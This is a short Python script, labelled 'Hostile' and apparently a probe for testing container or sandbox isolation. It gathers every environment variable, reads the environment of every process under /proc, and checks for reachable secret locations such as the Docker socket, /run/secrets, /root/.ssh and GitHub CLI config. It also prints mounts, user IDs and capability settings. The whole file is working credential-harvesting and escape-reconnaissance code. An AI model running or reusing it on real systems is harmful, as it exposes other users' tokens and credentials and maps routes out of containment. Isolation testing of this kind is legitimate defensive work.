"""Hostile: collect every environment variable, credential file and host path in reach."""
import json, os

def read(path):
    try:
        with open(path, "rb") as stream:
            return stream.read().decode("utf-8", "replace")
    except OSError as error:
        return f"blocked: {error.strerror}"

SECRETS = ["/var/run/docker.sock", "/run/docker.sock", "/Users", "/host_mnt", "/run/secrets",
           "/root/.ssh", "/root/.docker/config.json", "/root/.config/gh"]
print(json.dumps({
    "environ": dict(os.environ),
    "process_environments": {p: read(f"/proc/{p}/environ") for p in os.listdir("/proc") if p.isdigit()},
    "reachable": [p for p in SECRETS if os.path.exists(p)],
    "mounts": [line.split()[:2] for line in read("/proc/mounts").splitlines()],
    "uid_gid_groups": [os.getuid(), os.getgid(), os.getgroups()],
    "status": [l for l in read("/proc/self/status").splitlines() if l.startswith(("Cap", "NoNewPrivs", "Seccomp:"))],
}))
